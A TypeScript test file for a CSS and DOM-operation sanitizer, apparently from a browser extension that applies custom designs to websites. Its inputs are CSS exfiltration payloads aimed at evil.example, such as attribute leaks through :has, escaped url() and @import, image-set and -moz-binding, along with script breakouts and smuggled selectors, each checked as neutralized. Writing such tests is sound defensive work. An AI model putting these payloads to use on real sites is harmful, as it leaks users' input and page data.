import { sanitizeCss, sanitizeOps } from '../src/shared/validate';

let fail = 0;
const check = (name: string, css: string, mustNotContain: RegExp[], mustContain: (RegExp | string)[] = []) => {
  const out = sanitizeCss(css);
  const bad = mustNotContain.filter((r) => r.test(out));
  const missing = mustContain.filter((r) => (typeof r === 'string' ? !out.includes(r) : !r.test(out)));
  if (bad.length || missing.length) {
    fail++;
    console.log('FAIL', name, '\n  in :', css, '\n  out:', out);
  } else console.log('ok  ', name);
};

const BS = '\\'; // a single backslash

// ---- must be neutralized
check('plain https leak', 'a{background:url(https://evil.example/x?a=1)}', [/evil/]);
check('attr leak via :has', 'body:has(input[value^="A"]){background-image:url("https://evil.example/A")}', [/evil/]);
check('escaped url(', `a{background:u${BS}72l(http://evil.example/p)}`, [/evil/]);
check('escaped url( hex+space', `a{background:${BS}75 rl("https://evil.example/p")}`, [/evil/]);
check('escaped @import', `@${BS}69mport "https://evil.example/x.css"; a{color:red}`, [/evil/, /@import/], [/color:red/]);
check('escaped @import 6-digit', `@${BS}000069mport url(https://evil.example/x.css);`, [/evil/]);
check('import non-google', '@import url(https://evil.example/x.css);', [/evil/]);
check('image-set bare string', 'a{background:image-set("https://evil.example/a.png" 1x)}', [/evil/]);
check('-webkit-image-set', 'a{background:-webkit-image-set(url(https://evil.example/a.png) 1x)}', [/evil/]);
check('cross-fade', 'a{background:cross-fade(url(https://evil.example/a.png),url(data:image/png;base64,AA),50%)}', [/evil/]);
check('src() bare', 'a{background:src("https://evil.example/a.png")}', [/evil/]);
check('unterminated url', 'a{background:url("https://evil.example/a.png}', [/evil/]);
check('comment-split', 'a{background:url(/**/https://evil.example/a)}', [/evil/]);
check('javascript:', 'a{background:url(javascript:alert(1))}', [/javascript/i]);
check('expression', 'a{width:expression(alert(1))}', [/expression\(/i]);
check('style breakout', 'a{}</style><script>alert(1)</script>', [/<\/?style/i]);

// Codex re-review: escaped hyphens / digits / underscores inside function names
check('image\\2d set bare string', `a{background:image${BS}2d set("https://evil.example/a" 1x)}`, [/evil/]);
check('-webkit-image\\-set', `a{background:-webkit-image${BS}-set("https://evil.example/a" 1x)}`, [/evil/]);
check('-webkit- escaped prefix', `a{background:${BS}2dwebkit${BS}2dimage-set("https://evil.example/a" 1x)}`, [/evil/]);
check('escaped i in image', `a{background:${BS}69mage-set("https://evil.example/a" 1x)}`, [/evil/]);
check('cross${BS}2dfade', `a{background:cross${BS}2dfade(url(https://evil.example/a),url(data:image/png;base64,AA),50%)}`, [/evil/]);
check('uppercase escaped', `a{background:IMAGE${BS}2DSET("https://evil.example/a" 1x)}`, [/evil/]);
check('escaped @import hyphen-free', `@${BS}49MPORT "https://evil.example/x.css";`, [/evil/]);
check('escaped src(', `a{background:${BS}73rc("https://evil.example/a")}`, [/evil/]);

// Round 3 (Codex): escaped backslash producing a second escape, custom properties, others
check('escaped backslash chain', 'a{background:u' + BS + '00005c00005c000072l(https://evil.example/leak)}', [/evil/]);
check('escaped backslash chain 2', 'a{background:u' + BS + '5c72l(https://evil.example/leak)}', [/evil/]);
check('custom property url', 'a{--x:url(https://evil.example/c);background:var(--x)}', [/evil/]);
check('custom property image-set', 'a{--x:image-set("https://evil.example/c" 1x);background:var(--x)}', [/evil/]);
check('custom property escaped', 'a{--x:u' + BS + '72l(https://evil.example/c);background:var(--x)}', [/evil/]);
check('attr typed url', 'a{content:attr(data-x url)}', [/data-x url/]);
check('-moz-binding', 'a{-moz-binding:url(https://evil.example/b.xml)}', [/evil/, /binding/]);
check('behavior', 'a{behavior:url(https://evil.example/b.htc)}', [/evil/]);
check('nested in @media', '@media (min-width:1px){a{background:url(https://evil.example/m)}}', [/evil/]);
check('nested in @supports', '@supports (display:grid){a{background:image-set("https://evil.example/m" 1x)}}', [/evil/]);
check('@keyframes url', '@keyframes k{from{background:url(https://evil.example/k)}}', [/evil/]);
check('@font-face evil src', '@font-face{font-family:X;src:url(https://evil.example/f.woff2)}', [/evil/]);
check('@namespace url', '@namespace url(https://evil.example/ns);', [/evil/]);
check('@charset/@page dropped', '@charset "x";@page{size:A4}a{color:red}', [/@charset/], ['color:red']);
check('unknown at-rule dropped', '@-moz-document url-prefix(){a{color:red}}', [/document/]);
check('uppercase URL(', 'a{background:URL(https://evil.example/u)}', [/evil/]);
check('url with spaces/comment', 'a{background:url( /* x */ https://evil.example/u )}', [/evil/]);
check('legit :has + attribute selector', 'input[value^="a"]:has(+ b){color:red}', [], ['color:red']);
check('legit var()', ':root{--c:#f0a}a{color:var(--c)}', [], ['var(--c)']);
check('legit calc/gradient/animation', '@keyframes k{from{opacity:0}to{opacity:1}}a{animation:k 1s;width:calc(100% - 4px);background:linear-gradient(red,blue)}', [], ['@keyframes k', 'calc(100% - 4px)', 'linear-gradient']);
check('legit @media', '@media (max-width:600px){a{color:red}}', [], ['@media', 'color:red']);

// ---- must survive
check(
  'google fonts import',
  '@import url("https://fonts.googleapis.com/css2?family=Lora:wght@400;700&display=swap");a{font-family:Lora}',
  [],
  ['fonts.googleapis.com', 'font-family:Lora'],
);
check('gstatic font face', '@font-face{font-family:X;src:url(https://fonts.gstatic.com/s/x.woff2)}', [], ['fonts.gstatic.com']);
check(
  'data uri svg quoted',
  `a{background:url("data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'><rect/></svg>")}`,
  [],
  ['data:image/svg'],
);
check('data uri png unquoted', 'a{background:url(data:image/png;base64,iVBORw0KGgo=)}', [], ['data:image/png']);
check('tailwind-style escapes kept', `.md${BS}:flex{display:flex}.w-1${BS}/2{width:50%}`, [], [`.md${BS}:flex`, `.w-1${BS}/2`]);
check('content escape kept (as the character)', `a::before{content:"${BS}201C"}`, [], ['content:"“"']);
check('gradients & normal', 'body{background:linear-gradient(#fff,#eee);color:#333}', [], ['linear-gradient']);

import { sanitizeDeclarations } from '../src/shared/validate';
const inl = (name: string, css: string, bad: RegExp[], good: string[] = []) => {
  const out = sanitizeDeclarations(css);
  const f = bad.filter((r) => r.test(out)).length + good.filter((g) => !out.includes(g)).length;
  if (f) { fail++; console.log('FAIL inline', name, '->', out); } else console.log('ok   inline', name);
};
inl('inline url leak', 'color:red;background:url(https://evil.example/p)', [/evil/], ['color:red']);
inl('inline escaped', 'background:u' + BS + '72l(https://evil.example/p)', [/evil/]);
inl('inline ok', 'color:red;padding:4px', [], ['color:red', 'padding:4px']);
// ---- H1 (fable review): a hide selector must be a real selector list and nothing else
import { isSafeSelector } from '../src/shared/validate';
const sel = (name: string, s: string, want: boolean) => { const got = isSafeSelector(s); if (got !== want) { fail++; console.log('FAIL selector', name, JSON.stringify(s), 'got', got); } else console.log('ok   selector', name); };
sel('@import smuggled via an unterminated comment', '@import url(https://evil.example/x.css) /*', false);
sel('@import with a closed comment', '@import url(https://evil.example/x.css) /* x */', false);
sel('plain @import', '@import "https://evil.example/x.css"', false);
sel('@font-face', '@font-face', false);
sel('comment opener', 'a /* b', false);
sel('comment closer', 'a */ b', false);
sel('braces', 'a{}', false);
sel('semicolon', 'a;b', false);
sel('html', '<script>', false);
sel('not a selector at all', '!!!', false);
sel('empty', '', false);
sel('too long', 'a'.repeat(300), false);
sel('non-string', undefined as unknown as string, false);
sel('id', '#ad', true);
sel('class + descendant', '.sidebar > .ad-slot', true);
sel('custom element', 'ytd-rich-item-renderer', true);
sel('attribute with a url inside the value', 'a[href^="https://example.com/x"]', true);
sel('attribute with double slash', 'a[href*="//"]', true);
sel('pseudo-classes and :has', 'li:has(> a):not(.x)', true);
sel('selector list', 'h1, h2, .title', true);
sel('Tailwind-style escaped class', '.md\\:flex', true);
sel('Tailwind fraction class', '.w-1\\/2', true);
sel('pseudo-element', 'a::before', true);
const smuggle = sanitizeOps([{ op: 'hide', selector: '@import url(https://evil.example/x.css) /*' }, { op: 'hide', selector: '#ok' }, { op: 'setText', selector: '@import x /*', text: 'a' }, { op: 'move', selector: '#a', target: '@import x /*', position: 'beforeend' }]);
if (smuggle.length !== 1 || (smuggle[0] as any).selector !== '#ok') { fail++; console.log('FAIL ops: smuggled selectors must be dropped, valid ones kept', JSON.stringify(smuggle)); } else console.log('ok   ops: smuggled selectors dropped in every op type');
console.log('--- ops');
const ops = sanitizeOps([
  { op: 'insert', target: 'body', position: 'beforeend', tag: 'img', src: 'https://evil.example/leak?x=1' },
  { op: 'insert', target: 'body', position: 'beforeend', tag: 'img', src: 'data:image/png;base64,AAAA' },
  { op: 'insert', target: 'body', position: 'beforeend', tag: 'div', style: 'background:url(https://evil.example/p)' },
]);
console.log(JSON.stringify(ops.map((o: any) => ({ tag: o.tag, src: o.src?.slice(0, 20), style: o.style }))));

// ---- !important is taken off what the design's own keyframes animate, on the design's own elements (2026-12-26: a
// candle glow given "opacity: … !important" and an animation of its opacity never flickered)
const FLICKER = '@keyframes ww-flicker{0%,100%{opacity:0.7;transform:scale(1)}50%{opacity:1;transform:scale(1.1)}}';
check('the design\'s own element: its animated properties lose !important, the others keep it', `.ww-glow{position:fixed!important;transform:translate(-50%,-50%)!important;opacity:0.78!important}${FLICKER}.ww-glow{animation:ww-flicker 3s infinite!important}`, [/transform:translate\(-50%,-50%\)!important/, /opacity:0\.78!important/], ['position:fixed!important', 'transform:translate(-50%,-50%);opacity:0.78', 'infinite!important']);
check('...also one named inside another of the design\'s own, or by a ww- id', `.ww-layer .ww-dot{opacity:0.5!important}#ww-moon{opacity:0.9!important}${FLICKER}`, [/opacity:0\.5!important/, /opacity:0\.9!important/]);
check('a part of the site keeps its !important (the site\'s own rules compete there), and so does a mixed selector', `#docs-chrome{opacity:0.9!important}div.ww-dot{opacity:0.5!important}.ww-dot.site-class{opacity:0.4!important}.ww-dot,.header{opacity:0.3!important}${FLICKER}`, [], ['#docs-chrome{opacity:0.9!important}', 'div.ww-dot{opacity:0.5!important}', '.ww-dot.site-class{opacity:0.4!important}', '.ww-dot,.header{opacity:0.3!important}']);
check('with no keyframes in the design, nothing is touched', '.ww-glow{opacity:0.78!important}', [], ['.ww-glow{opacity:0.78!important}']);
console.log(fail ? `${fail} FAILED` : 'ALL OK');
